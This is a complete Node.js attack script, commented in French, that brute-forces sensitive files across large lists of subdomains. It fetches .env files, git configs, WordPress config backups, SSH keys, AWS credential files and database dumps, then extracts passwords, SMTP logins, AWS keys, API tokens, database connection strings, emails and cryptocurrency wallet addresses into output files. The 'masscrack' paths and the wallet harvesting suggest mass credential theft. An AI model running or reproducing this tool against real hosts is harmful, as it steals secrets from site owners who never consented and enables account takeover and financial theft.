#!/usr/bin/env node
/**
 * ⚡ CONFIG FILE HUNTER v1.0
 * Brute-force les fichiers de config sensibles sur une liste de subdomains
 * Cherche: .env, .git/config, wp-config.php.bak, config.js, backup.sql, etc.
 *
 * Usage:
 *   node config-hunter.js <subdomains.txt> [--output dir]
 *   node config-hunter.js /home/mass/pentest/omni/output/subdomain/example.com_masscrack_sd_1ee12230_1778431174256.txt
 */

const fs = require('fs');
const path = require('path');
const https = require('https');
const http = require('http');
const zlib = require('zlib');
const { spawn } = require('child_process');
const crypto = require('crypto');

// Paths sensibles à tester (top 50 les plus critiques)
const SENSITIVE_PATHS = [
  '/.env',
  '/.env.local',
  '/.env.production',
  '/.env.development',
  '/.env.backup',
  '/.env.bak',
  '/.env.old',
  '/.env.example',
  '/.git/config',
  '/.git/HEAD',
  '/wp-config.php',
  '/wp-config.php.bak',
  '/wp-config.php.old',
  '/wp-config.php~',
  '/wp-config.txt',
  '/config.php',
  '/config.php.bak',
  '/configuration.php',
  '/config.js',
  '/config.json',
  '/config.yml',
  '/config.yaml',
  '/settings.py',
  '/settings.js',
  '/settings.json',
  '/database.yml',
  '/database.json',
  '/database.js',
  '/credentials.json',
  '/credentials.yml',
  '/secrets.json',
  '/backup.sql',
  '/backup.zip',
  '/backup.tar.gz',
  '/db_backup.sql',
  '/dump.sql',
  '/admin/config.php',
  '/admin/.env',
  '/api/.env',
  '/api/config.js',
  '/app/config.js',
  '/appsettings.json',
  '/web.config',
  '/web.config.bak',
  '/.dockercfg',
  '/.docker/config.json',
  '/docker-compose.yml',
  '/docker-compose.yaml',
  '/Dockerfile',
  '/package.json',
  '/composer.json',
  '/Gemfile',
  '/requirements.txt',
  '/.npmrc',
  '/.pypirc',
  '/.aws/credentials',
  '/id_rsa',
  '/id_ed25519',
  '/.ssh/id_rsa',
  '/phpinfo.php',
  '/info.php',
  '/server-status',
  '/actuator/health',
  '/actuator/env',
  '/actuator/mappings',
  '/swagger.json',
  '/swagger.yaml',
  '/api-docs.json',
  '/openapi.json',
  '/graphql',
  '/.well-known/security.txt',
  '/admin/',
  '/phpmyadmin/',
  '/phpMyAdmin/',
  '/pma/',
  '/mysql/',
  '/db/',
];

class ConfigHunter {
  constructor(options = {}) {
    this.concurrency = options.concurrency || 50;
    this.timeout = options.timeout || 8000;
    this.outputDir = options.outputDir || '/home/mass/pentest/omni/output/config_hunter';
    this.minContentLength = options.minContentLength || 5; // Ignorer les réponses vides/minimales
  }

  async hunt(subdomainsFile) {
    // Charger les subdomains
    const raw = fs.readFileSync(subdomainsFile, 'utf8');
    const subdomains = [...new Set(
      raw.split('\n')
        .map(l => l.trim())
        .filter(l => l && !l.startsWith('#') && !l.startsWith('http'))
        .map(l => l.replace(/^https?:\/\//, '').replace(/\/$/, '').split(':')[0])
    )];
    console.log(`🎯 ${subdomains.length} subdomains chargés`);
    console.log(`🔍 ${SENSITIVE_PATHS.length} paths sensibles à tester par host`);
    console.log(`📊 Total: ${subdomains.length * SENSITIVE_PATHS.length} requêtes potentielles\n`);

    // Pre-filter: probe with httpx first to find live hosts
    console.log('📡 Phase 1: HTTPX probe (live hosts only)...');
    const tmpIn = `/tmp/ch_targets_${Date.now()}.txt`;
    const tmpOut = `/tmp/ch_live_${Date.now()}.txt`;
    fs.writeFileSync(tmpIn, subdomains.join('\n'));
    await this._spawnCmd(`/home/mass/go/bin/httpx -l "${tmpIn}" -t 200 -rl 500 -silent -o "${tmpOut}"`, 15);
    const live = fs.existsSync(tmpOut) ? fs.readFileSync(tmpOut, 'utf8').split('\n').filter(l => l.trim()) : [];
    console.log(`   ${live.length} live hosts\n`);

    // Phase 2: Brute-force les paths sur les live hosts
    console.log('🔨 Phase 2: Config brute-force...');
    fs.mkdirSync(this.outputDir, { recursive: true });

    const found = [];
    const allUrls = [];
    for (const host of live.slice(0, 5000)) { // Limiter à 5000 hosts max
      for (const p of SENSITIVE_PATHS) {
        allUrls.push(`https://${host}${p}`);
        allUrls.push(`http://${host}${p}`);
      }
    }

    console.log(`   ${allUrls.length} URLs à tester...`);
    const results = await this._batchFetch(allUrls, this.concurrency);

    // Filtrer les résultats intéressants
    for (const r of results) {
      if (!r || r.status >= 400 || r.body.length < this.minContentLength) continue;

      // Checker si le contenu ressemble vraiment à un fichier de config
      const isConfig = this._isConfigContent(r.body, r.url);
      if (isConfig) {
        const safeName = crypto.createHash('md5').update(r.url).digest('hex').slice(0, 10);
        const ext = path.extname(new URL(r.url).pathname) || '.txt';
        const outFile = path.join(this.outputDir, `${safeName}_${path.basename(new URL(r.url).pathname)}${ext}`);
        fs.writeFileSync(outFile, r.body);
        found.push({ url: r.url, status: r.status, size: r.body.length, file: outFile, type: isConfig });
        console.log(`   ✅ ${r.url} (${r.status}, ${r.body.length}B) → ${isConfig}`);
      }
    }

    // Phase 3: Lancer tous les extracteurs sur les fichiers trouvés
    console.log(`\n🔬 Phase 3: Deep extraction sur ${found.length} fichiers...`);
    const creds = this._extractAll(found);

    // Rapport final
    const report = {
      timestamp: new Date().toISOString(),
      input_file: subdomainsFile,
      total_subdomains: subdomains.length,
      live_hosts: live.length,
      urls_tested: allUrls.length,
      files_found: found.length,
      credentials: creds,
    };

    const reportFile = path.join(this.outputDir, 'HUNT_REPORT.json');
    fs.writeFileSync(reportFile, JSON.stringify(report, null, 2));

    console.log(`\n🏆 HUNT TERMINÉ`);
    console.log(`   📁 ${reportFile}`);
    console.log(`   🔑 ${creds.passwords.length} passwords`);
    console.log(`   📧 ${creds.smtp.length} SMTP creds`);
    console.log(`   ☁️  ${creds.aws.length} AWS keys`);
    console.log(`   💎 ${Object.values(creds.wallets).reduce((a,b)=>a+b.length,0)} wallets`);
    console.log(`   🗄️  ${creds.db.length} DB connections`);
    console.log(`   🎫 ${creds.apiKeys.length} API keys`);

    return report;
  }

  _isConfigContent(content, url) {
    const lower = content.toLowerCase();
    const urlLower = url.toLowerCase();

    // .env files
    if (urlLower.includes('.env') && /^[A-Z_]+[\s]*=[\s]*/.test(content)) return 'env_file';
    // Config files with credentials
    if (/DB_HOST|DB_PASSWORD|DATABASE_URL|MYSQL_|POSTGRES_|REDIS_|MONGO/.test(content)) return 'db_config';
    if (/SMTP_|MAIL_|EMAIL_HOST|sendgrid|mailgun/.test(content)) return 'smtp_config';
    if (/AWS_ACCESS|AWS_SECRET|AKIA|aws_access_key/.test(content)) return 'aws_creds';
    if (/JWT_SECRET|APP_KEY|APP_SECRET|SECRET_KEY|ENCRYPTION_KEY/.test(content)) return 'secret_keys';
    if (/password|username|login|credential/i.test(content) && content.length > 20 && content.length < 50000) return 'possible_creds';
    // WordPress config
    if (content.includes('DB_NAME') && content.includes('DB_USER')) return 'wp_config';
    // Git config
    if (urlLower.includes('.git/config') && content.includes('[remote')) return 'git_config';
    // JSON config
    if (/"(?:host|username|password|database|secret|token|key)"\s*:/.test(content)) return 'json_config';
    // PHP config
    if (/define\s*\(\s*['"]DB_/.test(content)) return 'php_config';
    // YAML config
    if (/^(?:database|smtp|aws|credentials|secrets)\s*:\s*$/m.test(content)) return 'yaml_config';

    return null;
  }

  _extractAll(found) {
    const creds = {
      smtp: new Set(),
      aws: new Set(),
      db: new Set(),
      apiKeys: new Set(),
      passwords: new Set(),
      emails: new Set(),
      wallets: { btc: new Set(), eth: new Set(), xmr: new Set(), sol: new Set(), xrp: new Set(), ltc: new Set(), doge: new Set() },
      all: new Set(),
    };

    const patterns = {
      smtp: [
        /MAIL_HOST[\s]*=[\s]*["']?([^"'\n\r]+)["']?/gi,
        /MAIL_USERNAME[\s]*=[\s]*["']?([^"'\n\r]+)["']?/gi,
        /MAIL_PASSWORD[\s]*=[\s]*["']?([^"'\n\r]+)["']?/gi,
        /smtps?:\/\/([^@]+):([^@]+)@/gi,
      ],
      aws: [
        /(AKIA|ASIA)[0-9A-Z]{16}/g,
        /AWS_SECRET_ACCESS_KEY[\s]*=[\s]*["']?([A-Za-z0-9\/+=]{40,})["']?/gi,
      ],
      db: [
        /DATABASE_URL[\s]*=[\s]*["']?([^"'\s]+)["']?/gi,
        /mysql:\/\/(?:[^:]+):([^@]+)@/gi,
        /postgres:\/\/(?:[^:]+):([^@]+)@/gi,
        /mongodb(?:\+srv)?:\/\/(?:[^:]+):([^@]+)@/gi,
        /DB_HOST[\s]*=[\s]*["']?([^"'\s]+)["']?/gi,
        /DB_PASSWORD[\s]*=[\s]*["']?([^"'\s]+)["']?/gi,
      ],
      apiKeys: [
        /(?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9_]{20,}/g,
        /sk-(?:live|test)_[A-Za-z0-9]{24,}/g,
        /(?:xox[baprs])-[A-Za-z0-9\-]+/g,
        /AIza[0-9A-Za-z\-_]{35}/g,
        /(?:sk-)[A-Za-z0-9]{32,}/g, // OpenAI
      ],
      passwords: [
        /(?:PASSWORD|PASS|SECRET|KEY|TOKEN)[\s]*=[\s]*["']([^"'\n\r]{4,200})["']/gm,
        /"(?:password|secret|api_key|token)"\s*:\s*"([^"]{4,200})"/gi,
      ],
      wallets: {
        btc: [/\b(bc1|[13])[a-km-zA-HJ-NP-Z02-9]{25,62}\b/g],
        eth: [/\b0x[a-fA-F0-9]{40}\b/g],
        xmr: [/\b[48][0-9AB][1-9A-HJ-NP-Za-km-z]{93}\b/g],
      },
    };

    for (const f of found) {
      try {
        const content = fs.readFileSync(f.file, 'utf8');

        for (const p of patterns.smtp) {
          for (const m of content.matchAll(p)) {
            creds.smtp.add(m[1] || m[2] || m[0]);
          }
        }
        for (const p of patterns.aws) {
          for (const m of content.matchAll(p)) {
            creds.aws.add(m[1] || m[0]);
          }
        }
        for (const p of patterns.db) {
          for (const m of content.matchAll(p)) {
            creds.db.add(m[1] || m[0]);
          }
        }
        for (const p of patterns.apiKeys) {
          for (const m of content.matchAll(p)) {
            creds.apiKeys.add(m[0]);
          }
        }
        for (const p of patterns.passwords) {
          for (const m of content.matchAll(p)) {
            const val = m[1];
            if (val && val.length >= 4 && val.length < 200) {
              creds.passwords.add(val);
            }
          }
        }
        // Wallets
        for (const m of content.matchAll(patterns.wallets.btc[0])) creds.wallets.btc.add(m[0]);
        for (const m of content.matchAll(patterns.wallets.eth[0])) creds.wallets.eth.add(m[0]);
        for (const m of content.matchAll(patterns.wallets.xmr[0])) creds.wallets.xmr.add(m[0]);

        // Emails
        for (const m of content.matchAll(/[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}/g)) {
          creds.emails.add(m[0]);
        }
      } catch {}
    }

    // Convert Sets to arrays
    const result = {};
    for (const [k, v] of Object.entries(creds)) {
      if (k === 'wallets') {
        result.wallets = {};
        for (const [coin, set] of Object.entries(v)) {
          result.wallets[coin] = [...set];
        }
      } else {
        result[k] = [...v];
      }
    }

    // Write pure output files
    for (const [cat, data] of Object.entries(result)) {
      if (cat === 'wallets') {
        for (const [coin, arr] of Object.entries(data)) {
          if (arr.length > 0) {
            fs.writeFileSync(path.join(this.outputDir, `WALLETS_${coin.toUpperCase()}.txt`), arr.join('\n'));
          }
        }
      } else if (data.length > 0) {
        fs.writeFileSync(path.join(this.outputDir, `${cat.toUpperCase()}.txt`), data.join('\n'));
      }
    }

    return result;
  }

  async _batchFetch(urls, concurrency) {
    const results = [];
    for (let i = 0; i < urls.length; i += concurrency) {
      const batch = urls.slice(i, i + concurrency);
      const batchResults = await Promise.allSettled(batch.map(u => this._fetchUrl(u)));
      for (const r of batchResults) {
        if (r.status === 'fulfilled' && r.value && r.value.status < 500) {
          results.push(r.value);
        }
      }
      if (i % (concurrency * 10) === 0 && i > 0) {
        process.stdout.write(`\r   ${i}/${urls.length} (${results.filter(r => r.status < 400).length} OK)...`);
      }
    }
    process.stdout.write('\r   Terminé.                                    \n');
    return results;
  }

  async _fetchUrl(url) {
    return new Promise((resolve) => {
      try {
        const parsed = new URL(url);
        const client = parsed.protocol === 'https:' ? https : http;
        const req = client.get(url, {
          timeout: this.timeout,
          headers: {
            'User-Agent': 'Mozilla/5.0 (compatible; ConfigHunter/1.0)',
            'Accept': '*/*',
          },
          rejectUnauthorized: false,
        }, (res) => {
          const chunks = [];
          let size = 0;
          const maxSize = 200 * 1024; // 200KB max

          res.on('data', c => {
            size += c.length;
            if (size <= maxSize) chunks.push(c);
          });
          res.on('end', () => {
            const raw = Buffer.concat(chunks);
            const encoding = (res.headers['content-encoding'] || '').toLowerCase();

            const decomp = (buf, enc) => new Promise((res, rej) => {
              if (enc.includes('gzip')) zlib.gunzip(buf, (e, d) => e ? rej(e) : res(d));
              else if (enc.includes('deflate')) zlib.inflate(buf, (e, d) => e ? rej(e) : res(d));
              else if (enc.includes('br')) zlib.brotliDecompress(buf, (e, d) => e ? rej(e) : res(d));
              else res(buf);
            });

            decomp(raw, encoding).then(decoded => {
              const body = decoded.toString('utf8');
              resolve({ url, status: res.statusCode, body, headers: res.headers });
            }).catch(() => {
              const body = raw.toString('utf8');
              resolve({ url, status: res.statusCode, body, headers: res.headers });
            });
          });
        });
        req.on('timeout', () => { req.destroy(); resolve(null); });
        req.on('error', () => { resolve(null); });
      } catch { resolve(null); }
    });
  }

  _spawnCmd(cmd, timeoutMin = 15) {
    return new Promise((resolve) => {
      const proc = spawn(cmd, { shell: true, stdio: 'pipe' });
      const timer = setTimeout(() => { proc.kill('SIGKILL'); resolve(); }, timeoutMin * 60 * 1000);
      proc.on('close', () => { clearTimeout(timer); resolve(); });
      proc.on('error', () => { clearTimeout(timer); resolve(); });
    });
  }
}

// CLI standalone
if (require.main === module) {
  const args = process.argv.slice(2);
  const hunter = new ConfigHunter({
    concurrency: args.includes('-c') ? parseInt(args[args.indexOf('-c') + 1]) : 50,
    outputDir: args.includes('-o') ? args[args.indexOf('-o') + 1] : '/home/mass/pentest/omni/output/config_hunter',
  });

  if (args[0] && fs.existsSync(args[0])) {
    hunter.hunt(args[0]).then(r => {
      console.log('\n✅ Done. Report:', path.join(hunter.outputDir, 'HUNT_REPORT.json'));
      process.exit(0);
    });
  } else {
    console.log('ConfigHunter v1.0 — Sensitive file brute-forcer');
    console.log('Usage: node config-hunter.js <subdomains.txt> [-c 50] [-o output_dir]');
    console.log('');
    console.log('Available subdomain files:');
    const sd = '/home/mass/pentest/omni/output/subdomain/';
    if (fs.existsSync(sd)) fs.readdirSync(sd).forEach(f => console.log(`  ${sd}${f}`));
  }
}

module.exports = ConfigHunter;